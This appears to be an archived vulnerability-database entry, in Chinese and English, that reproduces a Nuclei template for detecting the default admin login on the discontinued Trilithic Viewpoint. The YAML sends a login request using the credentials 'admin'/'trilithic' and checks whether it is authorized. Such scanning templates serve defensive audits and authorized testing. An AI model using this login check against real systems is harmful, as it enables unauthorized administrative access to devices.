---
title: 'trilithic-viewpoint-default: Trilithic Viewpoint Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Trilithic Viewpoint
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/viewpoint/trilithic-viewpoint-login.yaml
biupoc_url: https://poc.biu.life/ti/FVrOHb05ZqcE-Qg2vWlUTkLucxI5i9PDrmnJCTnbdwdZmFfL28HdW427Q2Y2_nya8ojTvP_3YdMTQDEcO2wrfAdpYlav
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.greynoise.io/resources/noiseletter-june-2025
- https://www.viavisolutions.com/en-us/literature/viewpoint-integrated-server-operation-manual-discontinued-manuals-user-guides-en.pdf
- https://www.viavisolutions.com/en-us/literature/new-dsp-family-creating-new-user-and-connecting-viewpoint-first-time-discontin-application-notes.pdf
- https://www.viavisolutions.com/en-us/products/discontinued/viewpoint-discontinued
- https://www.scribd.com/document/750003702/nykaa
---

# trilithic-viewpoint-default: Trilithic Viewpoint Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FVrOHb05ZqcE-Qg2vWlUTkLucxI5i9PDrmnJCTnbdwdZmFfL28HdW427Q2Y2_nya8ojTvP_3YdMTQDEcO2wrfAdpYlav) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Trilithic Viewpoint
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Trilithic Viewpoint application default admin credentials were discovered. Note this product has been discontinued.

## PoC

```yaml
id: trilithic-viewpoint-default

info:
  name: Trilithic Viewpoint Default Login
  author: davidmckennirey
  severity: high
  description: Trilithic Viewpoint application default admin credentials were discovered. Note this product has been discontinued.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: default-login,trilithic,viewpoint,vuln

http:
  - raw:
      - |
        POST /ViewPoint/admin/Site/ViewPointLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Cookie: trilithic_win_auth=false

        {u:"{{username}}", t:"undefined", p:"{{password}}", d:"", r:false, w:false}

    payloads:
      username:
        - admin
      password:
        - trilithic
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"authorized":true'
          - 'redirectUrl'
        part: body
        condition: and
# digest: 490a00463044022038390c69866e85488a6acbff189a6b975f8962c43a20d7f26cf434c1a9061914022067fc9309ab3b76c536f65babbcf74d7dc0e6749b34152b086907d6c10bd4b429:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_trilithic-viewpoint-default-trilithic-viewpoint-default-login.yaml`](../../pocs/2025/2025_trilithic-viewpoint-default-trilithic-viewpoint-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/viewpoint/trilithic-viewpoint-login.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.greynoise.io/resources/noiseletter-june-2025
- https://www.viavisolutions.com/en-us/literature/viewpoint-integrated-server-operation-manual-discontinued-manuals-user-guides-en.pdf
- https://www.viavisolutions.com/en-us/literature/new-dsp-family-creating-new-user-and-connecting-viewpoint-first-time-discontin-application-notes.pdf
- https://www.viavisolutions.com/en-us/products/discontinued/viewpoint-discontinued
- https://www.scribd.com/document/750003702/nykaa
